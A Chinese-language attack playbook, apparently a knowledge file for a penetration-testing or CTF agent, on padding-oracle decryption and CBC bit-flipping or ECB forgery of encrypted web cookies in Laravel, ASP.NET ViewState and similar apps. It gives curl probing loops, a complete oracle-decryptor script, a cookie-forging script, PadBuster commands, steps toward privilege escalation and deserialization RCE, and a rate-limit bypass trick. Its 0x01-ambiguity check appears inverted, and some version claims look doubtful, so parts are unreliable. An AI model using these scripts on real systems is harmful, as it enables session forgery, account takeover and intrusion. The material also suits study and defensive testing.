---
title: Web 侧填充预言与 CBC 位翻转
categories: ["web"]
topics: ["CBC 填充预言", "PKCS#7 校验", "加密 cookie 解密", "CBC 位翻转", "ECB 块重排"]
signals: ["laravel_session", "__VIEWSTATE", "rememberMe", "Could not decrypt the data", "padblock corrupted", "bad decrypt"]
load_when: 目标回传 base64 密文 cookie/隐藏域，且改密文后出现两类可区分的解密错误（消息、状态码或耗时不同）时，加载本文做填充预言解密与明文伪造。
---

# Web 侧填充预言与 CBC 位翻转

> **适用版本**：Laravel 5.4–5.6.6（无 MAC 段，可打 oracle）与 10.x（`iv`/`value`/`mac`/`tag` 结构，MAC 先于解密校验）；ASP.NET 2.0–4.0（CVE-2010-3332）；Apache Shiro ≤1.2.4（`rememberMe`）；任意调用 `openssl_decrypt`/`AES/CBC/PKCS5Padding` 的业务代码
> **最后更新**：2026-12-06
> **覆盖**：CBC 解密与 PKCS#7 校验、oracle 的三类来源、逐块恢复脚本、Laravel cookie 结构与 CVE-2018-15133、ViewState 的 `enableViewStateMac`、CBC 位翻转与 ECB 重排
> **边界**：分组密码的数学推导与 Bleichenbacher/POODLE 见 `knowledge/crypto-block-ciphers.md`、`knowledge/crypto-protocol-attacks.md`；Laravel 的完整攻击面见 `knowledge/web-laravel.md`，Shiro 的 gadget 构造见 `knowledge/web-shiro-deserialization.md`，本文只讲「HTTP 上的 oracle 判定 + 密文算术」
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：请求/响应里出现**长度是 16 的整数倍、base64 后带 `=`** 的密文；cookie 名带 `session`/`token`/`auth`/`remember`；表单里有 `__VIEWSTATE`；`Set-Cookie` 的值 urldecode 后能 `json.loads` 出 `{"iv":...,"value":...,"mac":...}`。

**5 分钟命令清单**：

```bash
# 1. 抓一个密文并按 base64 还原，看块对齐与结构
curl -sSI http://TARGET/ | grep -iE 'set-cookie|__viewstate' | tee /tmp/h.txt

# 2. 判断是「JSON(iv+value) 包裹」还是「裸密文」
python3 - <<'PY'
import base64,json,urllib.parse
v="PASTE_COOKIE_HERE"
raw=base64.b64decode(urllib.parse.unquote(v)+"=="[:(-len(v))%4])
print("len:",len(raw), "mod16:",len(raw)%16)
try: print("json keys:", list(json.loads(raw).keys()))
except Exception: print("not json; head:", raw[:8].hex())
PY

# 3. 差分探针：只改最后一个字节，观察三类信号
for b in 00 01 02 ff; do
  curl -s -o /tmp/r.$b -w "%{http_code} %{size_download} %{time_total}\n" \
    -H "Cookie: session=$(python3 -c "import base64,sys;d=bytearray(base64.b64decode('PASTE'));d[-1]=0x$b;print(base64.b64encode(d).decode())")" \
    http://TARGET/profile
  grep -oiE 'decrypt|padding|mac|invalid|corrupt|bad' /tmp/r.$b | sort -u | tr '\n' ' '; echo
done

# 4. 同一密文重复提交 3 次，看响应是否稳定（排除随机 nonce）
for i in 1 2 3; do curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -H "Cookie: session=PASTE" http://TARGET/profile; done
```

| 现象 | 推断 |
| --- | --- |
| 坏密文返回 `Could not decrypt the data.`，好密文 200 | Laravel 5.x 无 MAC 段的典型 oracle，可直接逐块解 |
| 坏密文返回 `The MAC is invalid.` | Laravel ≥5.6.7：MAC 在解密**之前**校验，padding oracle 不成立 |
| 坏密文返回 `padblock corrupted` / `bad decrypt` | PHP `openssl_decrypt` 原生错误被回显，oracle 成立 |
| 坏密文 500、好密文 302 | 状态码即 oracle，连错误消息都不用 |
| 两类坏密文耗时差 >30ms 且稳定 | 时间型 oracle（填充错误提前 return，合法填充走到 RSA/JSON 解析） |
| 解出来是 `a:1:{...}` / `O:8:"stdClass"` | 解密后 `unserialize`，解出明文即可配合 gadget 打 RCE |
| 相同明文段在密文里重复出现 | ECB，优先做块重排而不是 oracle |

## 核心知识点

### CBC 解密与 PKCS#7 校验

CBC 逐块解密，第 i 块的明文是 `P_i = D_K(C_i) ⊕ C_{i-1}`（`C_0` 即 IV）。PKCS#7 在明文末尾补 `n` 个值为 `n` 的字节，`n ∈ [1,16]`；明文正好是 16 的整数倍时补一整块 `0x10`。服务端校验伪代码（`openssl`/Java `PKCS5Padding`/.NET `PaddingMode.PKCS7` 行为一致）：

```python
last = pt[-1]
if last < 1 or last > 16:  raise BadPadding
if pt[-last:] != bytes([last]) * last: raise BadPadding   # 逐字节比对
return pt[:-last]
```

**关键**：只要「末字节等于末尾连续相同字节的个数」，解密就算成功——攻击者不需要知道 key，只需要一个能区分「填充合法 / 非法」的二元信号。

### oracle 的三类来源

1. **错误消息差异**：`Could not decrypt the data.` vs `The MAC is invalid.` vs 业务 500。最可靠，一个 `in` 判断即可。
2. **状态码差异**：400/500 vs 302/200。常用于异常被统一包装成 JSON 的场景。
3. **时间差异**：填充错误在 `openssl_decrypt` 就返回（~1ms），合法填充会继续走 JSON 解析、DB 查询、模板渲染（~30–300ms）。要求同机房、多轮取中位数、先做 A/A 测试确认抖动小于阈值。

第四类是**副作用差异**：合法填充会写审计日志、`Set-Cookie` 刷新、返回不同缓存头。CTF 里常见于「错误页被统一但日志接口可读」。

### 经典三步

1. **找 `0x01`**：固定目标块 `C_i`，遍历伪造的 `C'_{i-1}` 最后一个字节 0..255，命中「填充合法」时，说明末字节被解成 `0x01`，于是 `I_i[15] = g ⊕ 0x01`（`I_i = D_K(C_i)` 是中间值）。
2. **逐字节伪造中间值**：已知 `I_i[k+1..15]` 后，令 `pad = 16-k`，构造 `C'_{i-1}[j] = I_i[j] ⊕ pad`（`j>k`），再遍历 `C'_{i-1}[k]`，命中即 `I_i[k] = g ⊕ pad`。
3. **还原上一块**：`P_i = I_i ⊕ C_{i-1}`（用**原始** `C_{i-1}`）。`P_1 = I_1 ⊕ IV`，IV 未知时把 IV 当作一个待解块，用「填充合法性」反推（只需 16 字节一组的最后一次遍历）。

`0x01` 有一个经典歧义：命中 `0x01` 的 g 也可能让末两字节变成 `0x02 0x02`。判别方法是把 `C'_{i-1}[14]` 翻转一位再测一次——若仍合法则是 `0x02` 情形，跳过该 g。脚本里用「双探针确认」处理。

### Laravel：cookie 的真实结构与 CVE-2018-15133

Laravel 10.x 的 `Encrypter::encrypt()`（`src/Illuminate/Encryption/Encrypter.php`）产出 `base64(json_encode(['iv'=>b64(iv),'value'=>b64(ct),'mac'=>hex,'tag'=>b64(tag)]))`：

```php
$mac = $aead ? '' : hash_hmac('sha256', $iv.$value, $this->key);   // CBC：mac 覆盖 iv.value 的 base64 串
return base64_encode(json_encode(compact('iv','value','mac','tag')));
```

- `encrypt($v, $serialize = true)` 默认 `serialize()` 后再加密；`encryptString()` 传 `false`。cookie 中间件 `EncryptCookies` 默认对**所有** cookie 走 `serialize=true`，所以解出来的明文是 `s:5:"guest";` 这类 PHP 序列化串——这既是 readable 的判据，也是 gadget 入口。
- 密钥是 `APP_KEY` 去 `base64:` 后的 32 字节（`aes-256-cbc`）；`supported` 只允许 `aes-128/256-cbc/gcm` 四种。
- **CVE-2018-15133**：Laravel ≤5.5.40 与 5.6.0–5.6.29，「对不可信的 `X-XSRF-TOKEN` 值执行 `unserialize`」→ 需要 `APP_KEY`，属于「有 key 就能前置 RCE」，**不是**无 key 解密。审阅时别把它和 padding oracle 混为一谈。
- 真正的 padding oracle 只存在于**无 MAC 段**（≤5.6.6）：那时 `decrypt()` 先 `openssl_decrypt` 再校验，填充失败与成功可区分；5.6.7 之后 `getJsonPayload()` 先 `validMac()`（`hash_equals`），伪造的 `C'_{i-1}` 必然先撞 MAC 错误，oracle 消失。

### ASP.NET ViewState 的 `enableViewStateMac`

ViewState 是 base64 的 `ObjectStateFormatter` 输出，可只签名（`validationKey`+HMAC）或再加密（`decryptionKey`+AES/3DES）。历史分水岭：

- **.NET ≤4.0**：`<pages enableViewStateMac="false" />` 生效 → 无签名，可直接改明文；或者只签名不加密，改密文不校验。CVE-2010-3332（MS10-070）就是「解密失败时返回详细错误码」，构成对 ViewState 的填充预言，可解密与篡改 `__VIEWSTATE`。
- **.NET ≥4.5.2**：MAC 强制，`enableViewStateMac=false` 被忽略/抛错，只能拿 `machineKey` 伪造（`ysoserial.net -p ViewState`）。这条线的细节见 `knowledge/web-dotnet.md`。

### CBC 位翻转：不改长度地改明文

`P_i = D_K(C_i) ⊕ C_{i-1}`，因此翻转 `C_{i-1}` 的第 k 字节会让 `P_i` 的第 k 字节同步翻转，**但 `C_{i-1}` 同时也是第 i-1 块的密文**，那一块会变成乱码。所以位翻转的适用条件是：目标字段在**第一块**（翻转 IV，无副作用），或前面那块是填充/可丢弃字段（如 `{"user":"guest","x":"AAAA"}` 里 AAAA 所在块）。

`user=guest` → `user=admin!` 的字节差：`guest` 与 `admin` 等长（5 字节），`!` 顶掉尾字节，直接算 `xor`：

```python
want, have = b"user=admin!", b"user=guest"
diff = bytes(a ^ b for a, b in zip(want, have))
# 把 diff 异或到对应块的 C_{i-1}（第一块则异或到 IV）
```

### ECB 块重排与 cut-and-paste

ECB 相同明文块 → 相同密文块，且块间无依赖。攻击形态：① 把 `role=user` 块整块换成管理员的同名块；② 截断尾部块（去掉含 `is_admin=false` 的块）；③ 用「可控输入 + 位移」把目标字段推到能整块替换的位置（典型是注册接口把 `email` 与 `role` 拼在一起提交）。

判定：提交 32 个相同字符，密文里出现重复 16 字节块即 ECB；或用「逐字节增长输入、观察密文长度跳变点」确定前缀长度（与 AES-ECB 逐字节爆破同一套手法）。

## 攻击链与解题流程

### Step 1 拿到密文并判定密码学形态
**目的**：区分 CBC/ECB/CTR，决定走 oracle 还是位翻转。
**命令**：`curl -sSI http://TARGET/ | grep -i set-cookie`；用上文 Python 片段算 `len%16` 与 JSON 键；再提交 32 个 `A` 观察是否有重复块。
**失败分支**：长度不是 16 的倍数 → 可能是 base64(密文) 再套一层 urlencode 或 hex；先做 `unquote`/`unhexlify`。密文块无重复但改一位后整段全变 → CBC 或 CTR，继续 Step 2。改一位只影响一个块 → ECB。

### Step 2 建立稳定的二元 oracle
**目的**：把「填充是否合法」压成 `True/False`，且误判率 <1%。
**命令**：对同一个坏密文发 5 次，记录 `(status, len, body 关键词, time)`；再对原始好密文发 5 次做基线。写 `oracle(ct) -> bool` 时优先用「响应里是否出现 decrypt/padding 关键词」，其次状态码，最后时间。
**失败分支**：5 次结果不一致 → 去掉时间维度，改用消息/状态码；仍然抖动说明密文里有 nonce 或服务端做了随机化，此路不通。错误消息被统一 → 试**长度**维度（合法填充时后续业务可能返回更长 JSON）或副作用（日志/审计接口）。

### Step 3 泛洪找 `0x01` 并逐块恢复
**目的**：得到中间值 `I_i`，进而得到明文。
**命令**：直接跑本文「模板 1」，或 `perl padBuster.pl http://TARGET/profile PASTE_COOKIE 16 -cookies "session=PASTE_COOKIE" -plaintext ""`。
**失败分支**：某个字节 256 次全不命中 → ① 该字节的 `pad` 计算错（`pad=16-k`，k 从 0 起）；② oracle 判据写反；③ 块大小不是 16（DES/3DES 是 8，SM4 是 16）；④ 密文被截断导致最后一块不完整，先补齐或换块。

### Step 4 解出明文并定位可伪造字段
**目的**：找到 `user`/`role`/`is_admin`/`balance` 这类决定权限的字段及其块偏移。
**命令**：把恢复出的明文按 16 字节切块打印，标出目标字段落在第几块、第几字节；若字段跨块，记录跨块边界。
**失败分支**：明文是 `serialize()` 串 → 用 `php -r 'var_dump(unserialize($argv[1]));'` 解析，注意长度前缀 `s:5:` 必须同步改，否则反序列化失败（改为同长度值最省事）。

### Step 5 伪造目标明文
**目的**：把「能解密」变成「能提权」。
**命令**：优先**位翻转**（不需要重加密）；字段在第一块就翻 IV，否则翻 `C_{i-1}` 并要求前一块可丢弃。若前块不可丢，改用 oracle 的**加密模式**（PadBuster 的 `-encrypt`：从最后一块往前推，构造 `I_i` 使 `P_i` 等于目标明文）。
**失败分支**：翻转后 500 且日志提示反序列化失败 → 明文长度前缀对不上，改同长度 payload；服务端同时校验 MAC → 只能走「拿到 key 后本地重算 MAC」（Laravel ≥5.6.7 的正路）。

### Step 6 落地验证
**目的**：证明影响（越权数据、admin 面板、flag）。
**命令**：带着伪造 cookie 请求 `/admin`、`/api/me`；对比原身份的响应差异，保存两份响应做证据。
**失败分支**：cookie 生效但权限没变 → 权限来自服务端 session 而非 cookie 内容，转 session 伪造或业务越权（见 `knowledge/web-idor-mass-assignment.md`）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 只校验末字节 | 自研 `unpad` 只看 `pt[-1]` | 仍需 256 次/字节，但可用「末字节 = pad」构造，命中率更高 |
| `0x00` 当合法填充 | .NET/Java 部分实现容忍尾部 0 | 可直接用全 0 块做探针，省掉 `0x01` 歧义处理 |
| 双重编码密文 | base64 → urlencode → hex | 先按 `unquote` → `b64decode` 还原；发送时逆序编码，别在中间层丢字节 |
| JSON 包裹 `iv`+`value` | Laravel/自研 `{"iv":..,"value":..}` | 只改 `value` 的某一块，`iv` 保持原样；若改 `iv` 则影响第一块 |
| 错误消息统一但状态码不同 | 统一异常处理器 | 用 200/302 vs 400/500 做 oracle；注意 302 的 `Location` 也可能不同 |
| 时间型 oracle | 填充错误提前 return | 每字节取 5 次中位数，先做 A/A 测试；阈值取基线 ±3σ |
| 压缩后加密 | 明文先 gzip/deflate 再 CBC | 填充预言仍可用，但恢复的是压缩流；长度差异还可做 CRIME 式侧信道 |
| 只加密不填充 | CTR/CFB/OFB | 无 padding oracle，但**位翻转完全自由**（无块间污染），直接改目标字节 |
| AEAD（GCM/CCM） | Laravel 10+ 默认 `aes-256-gcm` | tag 校验先于一切，无 oracle；只能拿 key 重算 tag |
| 截断丢块 | 服务端不校验总长度 | 丢最后一个密文块 = 丢掉一块明文（常是 JSON 尾部），可绕过尾部校验字段 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| python3 + requests | 打 HTTP oracle | 3.10+，`requests` 2.31+ |
| pycryptodome | 本地验证 CBC/ECB | `Crypto.Cipher.AES`，`pad`/`unpad` 手写更可控 |
| PadBuster | 现成的 oracle 自动化 | `strozfriedberg/PadBuster`（原 GDS），Perl，支持 `-decrypt`/`-encrypt`/`-cookies` |
| openssl CLI | 快速判 cipher/padding | `openssl enc -aes-256-cbc -d -K <hex> -iv <hex>`，`-nopad` 看原始填充 |
| php-cli | 解 Laravel/PHP 序列化明文 | `unserialize()` + `var_dump`，注意 PHP 8 对未定义类抛 `__PHP_Incomplete_Class` |
| ysoserial.net | ViewState 伪造（已知 machineKey） | 见 `knowledge/web-dotnet.md` |

### 模板 1：通用 HTTP 填充预言解密器

```python
#!/usr/bin/env python3
"""pad_oracle.py —— 通用 CBC padding oracle 解密
用法: python3 pad_oracle.py <url> <cookie_name> <cipher_b64> [--field session] [--block 16]
判据: 依次尝试 body 关键词 -> 状态码 -> 耗时；可用 --expect 覆盖
"""
import base64, sys, time, statistics, requests

URL, CNAME, CT_B64 = sys.argv[1], sys.argv[2], sys.argv[3]
BLK = 16
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})
BAD_WORDS = (b"decrypt", b"padding", b"corrupt", b"bad", b"invalid")

def raw(ct: bytes) -> str:
    return base64.b64encode(ct).decode()

def probe(ct: bytes):
    t0 = time.time()
    r = S.get(URL, cookies={CNAME: raw(ct)}, timeout=10)
    dt = time.time() - t0
    body = r.content.lower()
    hit = any(w in body for w in BAD_WORDS)
    return (not hit) and r.status_code < 500, r.status_code, dt

def oracle(ct: bytes, expect=None) -> bool:
    ok, code, dt = probe(ct)
    if expect == "status":
        return code < 400
    if expect == "time":
        return statistics.median([probe(ct)[2] for _ in range(3)]) < 0.15
    return ok

def recover_block(prev: bytes, cur: bytes, expect=None) -> bytes:
    """返回该块的中间值 I = D_K(cur)"""
    inter = bytearray(BLK)
    for pos in range(BLK - 1, -1, -1):
        pad = BLK - pos
        for g in range(256):
            forged = bytearray(BLK)
            forged[pos] = g
            for j in range(pos + 1, BLK):
                forged[j] = inter[j] ^ pad
            if not oracle(bytes(forged) + cur, expect):
                continue
            if pad == 1:                       # 0x01 歧义：双探针确认
                alt = bytearray(forged); alt[BLK - 2] ^= 0xFF
                if oracle(bytes(alt) + cur, expect):
                    continue
            inter[pos] = g ^ pad
            break
        else:
            raise SystemExit(f"[-] byte {pos} 无解：检查 block size / 判据 / 编码层")
    return bytes(inter)

ct = base64.b64decode(CT_B64 + "=" * ((-len(CT_B64)) % 4))
assert len(ct) % BLK == 0, f"密文长度 {len(ct)} 不是 {BLK} 的倍数"
blocks = [ct[i:i + BLK] for i in range(0, len(ct), BLK)]
plain = b""
for i in range(1, len(blocks)):
    inter = recover_block(blocks[i - 1], blocks[i])
    plain += bytes(a ^ b for a, b in zip(inter, blocks[i - 1]))
    print(f"[+] 块 {i}: {plain[-BLK:]!r}", file=sys.stderr)
print(repr(plain))
```

### 模板 2：CBC 位翻转与 ECB 重排构造器

```python
#!/usr/bin/env python3
"""forge.py —— 位翻转 / ECB 块替换
用法:
  python3 forge.py flip <cipher_b64> <block_index> <offset> <orig_byte> <new_byte>
  python3 forge.py ecb  <cipher_b64> <src_block> <dst_block>
"""
import base64, sys

def b64d(s): return base64.b64decode(s + "=" * ((-len(s)) % 4))
def b64e(b): return base64.b64encode(b).decode()
BLK = 16

mode = sys.argv[1]
ct = bytearray(b64d(sys.argv[2]))
if mode == "flip":
    blk, off, old, new = map(lambda x: int(x, 0), sys.argv[3:7])
    base = (blk - 1) * BLK                      # 翻 C_{blk-1}；blk=1 时即 IV
    ct[base + off] ^= old ^ new
elif mode == "ecb":
    src, dst = int(sys.argv[3]), int(sys.argv[4])
    ct[dst * BLK:(dst + 1) * BLK] = ct[src * BLK:(src + 1) * BLK]
else:
    raise SystemExit("mode: flip|ecb")
print(b64e(bytes(ct)))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 MAC 错误当填充错误 | 每字节都「命中」多个 g，解出乱码 | 先跑 Step 2 的 A/A 基线：同一密文重复提交结果必须一致；Laravel ≥5.6.7 直接放弃 oracle |
| `0x01` 歧义未处理 | 最后一个字节解错，整块乱码 | 命中 `g` 后翻转 `forged[14]` 再测一次，仍合法则跳过 |
| 块大小写死 16 | DES/3DES 目标只有 8 字节块，全错 | 密文长度能被 8 整除但不能被 16 整除 → 块大小 8 |
| 忘了 `C_0` 是 IV | 第一块明文错误，其余全对 | 第一块单独处理：`P_1 = I_1 ⊕ IV`，IV 需从接口取 |
| base64 补齐字符被服务端拒绝 | 提交 `=` 后 400，去掉又解不出 | 用 `base64.b64encode` 标准输出，别手写 `+`/`/` 替换 |
| 明文长度对不上 | 位翻转后反序列化失败/500 | 伪造值必须与原值**等长**（`guest`→`admin` 需补 1 字节填充位） |
| 时间维度噪声主导 | 阈值飘，解出乱码 | 先做 20 次 A/A，确认 `median(bad) - median(good) > 3σ` 再用 |
| 以为 GCM 也能 oracle | Laravel 10+ 无论如何取不到信号 | 检查 payload 是否带 `tag`；带 tag 就只剩「拿 key」一条路 |
| 只改最后一块就以为改的是目标字段 | 权限没变 | 打印每块明文，确认字段的块偏移后再翻对应 `C_{i-1}` |
| oracle 有速率限制 | 跑到一半全 429 | 加 `time.sleep`、换 `X-Forwarded-For`（见 `knowledge/web-api-rate-limit-bypass.md`） |

## 进阶方向

- **加密模式（oracle → 伪造）**：PadBuster 的 `-encrypt` 从最后一块反向推导，能构造**任意**明文而不必等长；把它和「反序列化 gadget」串起来就是无 key 的 RCE 链。
- **压缩侧信道**：明文先压缩再 CBC 时，用密文长度差做 CRIME/BREACH 式恢复（对 `csrf_token` 尤其有效），比逐字节 oracle 快一个数量级。
- **源码级审计点**：全局搜 `openssl_decrypt`、`AES/CBC/PKCS5Padding`、`Cipher.getInstance`、`pkcs7_unpad`，再搜这些调用点的 `catch` 分支是否把异常类型写进响应；`hash_equals` 缺失的 MAC 比较还能叠加时序攻击。
- **ASP.NET 侧延伸**：CVE-2010-3332 的现代变体是「只签名不加密 + 可关 MAC」的老站点；拿到 `web.config` 后直接用 `ysoserial.net` 生成 ViewState，不必再做 oracle。
- **与业务链组合**：解出的明文常是「会话 token / 用户 id / 权限位」，优先伪造后者；若明文里有签名过的下载链接，改路径比改权限更容易拿数据。

## 参考来源

1. Laravel Framework `Encrypter.php`（10.x 源码，`iv`/`value`/`mac`/`tag` 与 `validMac` 顺序） — https://raw.githubusercontent.com/laravel/framework/10.x/src/Illuminate/Encryption/Encrypter.php（访问于 2026-12-06）
2. NVD：CVE-2018-15133（Laravel 对 `X-XSRF-TOKEN` 的 `unserialize`） — https://nvd.nist.gov/vuln/detail/cve-2018-15133（访问于 2026-12-06）
3. CVE Record：CVE-2010-3332（ASP.NET ViewState 解密错误码 → padding oracle） — https://www.cve.org/CVERecord?id=CVE-2010-3332（访问于 2026-12-06）
4. Microsoft Security Bulletin MS10-070（ASP.NET Padding Oracle） — https://learn.microsoft.com/en-us/security-updates/securitybulletins/2010/ms10-070（访问于 2026-12-06）
5. PadBuster（GDS / strozfriedberg，`-decrypt`/`-encrypt` 用法） — https://github.com/strozfriedberg/PadBuster（访问于 2026-12-06）
6. OWASP WSTG 13.2：Padding Oracle — https://wstg.owasp.org/latest/13-Weak_Cryptography/02-Padding_Oracle（访问于 2026-12-06）
7. RFC 5652 §6.3（PKCS#7/CMS 填充与内容加密） — https://www.rfc-editor.org/rfc/rfc5652#section-6.3（访问于 2026-12-06）
8. Microsoft：`enableViewStateMac` 在 4.5.2 后不可关闭 — https://github.com/microsoft/dotnet/blob/main/Documentation/compatibility/no-longer-able-to-set-enableviewstatemac-to-false.md（访问于 2026-12-06）
